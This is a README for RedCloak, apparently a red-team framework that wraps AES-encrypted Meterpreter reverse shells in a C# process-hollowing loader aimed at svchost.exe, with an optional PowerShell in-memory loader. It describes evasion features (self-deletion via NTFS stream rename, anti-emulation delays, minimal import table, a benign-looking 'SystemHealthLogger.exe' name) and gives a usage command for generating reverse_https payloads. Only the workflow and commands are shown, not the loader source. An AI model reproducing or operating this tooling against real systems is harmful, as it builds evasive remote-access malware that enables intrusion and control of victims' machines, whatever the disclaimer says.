
# RedCloak — AES Shellcode Builder & Loader

RedCloak is a red-team automation framework that generates AES-encrypted Meterpreter shellcode, embeds it into a C# process-hollowing loader, and optionally produces a PowerShell reflective loader — all in one workflow.

Builds entirely from Linux (Kali, WSL, any distro) and produces a .NET EXE that runs on Windows 10/11 targets.

> This tool is designed strictly for educational, red-team, and lab environments.

---

## Features

Automatically generates:

- `windows/x64/meterpreter/reverse_tcp`
- `windows/x64/meterpreter/reverse_https`
- Uses `msfvenom` natively on Linux

Encrypts raw shellcode using:

- AES-256 (CryptoAPI-compatible)
- SHA-256 key derivation, CBC mode, zero IV, PKCS7 padding

Injects encrypted payload into a C# process hollowing loader:

- Targets `svchost.exe`
- Entry point overwrite
- Runtime AES decryption in memory via CryptoAPI
- Self-deletes from disk before injection (NTFS stream rename)
- Anti-emulation delay (randomized sleep with timing check)
- APIs resolved dynamically via LoadLibrary/GetProcAddress (minimal IAT)

Builds everything automatically using:

- Mono `mcs` compiler (no Visual Studio or MSBuild needed)
- Runs on any Linux system

Generates a PowerShell reflection loader (`rev.ps1`):

- GZip + Base64 compressed
- In-memory execution only

Clean output structure per payload:

- Encrypted shellcode
- AES key material
- Final EXE
- PS1 loader
- Archived C# source (`RedCloak.cs`)

---

## Requirements

### Build Host (Linux)
- Kali Linux, WSL, or any Linux distro
- Python 3.8+
- Mono (`mcs`) — `apt install mono-mcs`
- Metasploit Framework (`msfvenom`) — `apt install metasploit-framework`

### Python Dependencies
```
pip install pycryptodome colorama
```

### Target (Windows)
- Windows 10 / 11
- .NET Framework 4.x (pre-installed on all modern Windows)

---

## Usage

```
python3 redcloak.py --lhost 127.0.0.1 --lport 443 --payload windows/x64/meterpreter/reverse_https
```

### Supported Payloads

- `windows/x64/meterpreter/reverse_tcp`
- `windows/x64/meterpreter/reverse_https`


![RedCloak Usage Demo](RedCloak.png)

---

## Output Structure

Each run produces a dedicated folder:

```
output/
└── windows_x64_meterpreter_reverse_https_127_0_0_1_443/
    ├── SystemHealthLogger.exe   # Final C# loader
    ├── shellcode.bin            # Raw shellcode
    ├── payload.txt              # AES key + encrypted payload
    ├── rev.ps1                  # PowerShell reflective loader
    └── RedCloak.cs              # Archived patched C# source
```

---

## How It Works (High-Level)

1. `msfvenom` generates raw shellcode (native Linux call)
2. Shellcode is AES-256 encrypted using Python (CryptoAPI-compatible)
3. AES key + ciphertext embedded into C# loader
4. Loader compiled with Mono `mcs`
5. Loader (on Windows target):
    - Anti-emulation delay (15-30s randomized sleep with timing check)
    - Self-deletes from disk (NTFS stream rename + cleanup)
    - Decrypts shellcode in memory via CryptoAPI
    - Spawns suspended `svchost.exe`
    - Overwrites entry point with decrypted shellcode
    - Resumes execution
6. Optional PowerShell loader reflectively loads the EXE (self-deletion skipped)

---

## Disclaimer

This project is provided for educational and authorized red-team use only.

The author takes no responsibility for:

- Unauthorized access
- Misuse in production environments
- Illegal activities of any kind

> Use responsibly. Test ethically.

---

**Author**: Narasimha Tiruveedula
**LinkedIn**: [https://www.linkedin.com/in/narasimhatiruveedula/](https://www.linkedin.com/in/narasimhatiruveedula/)
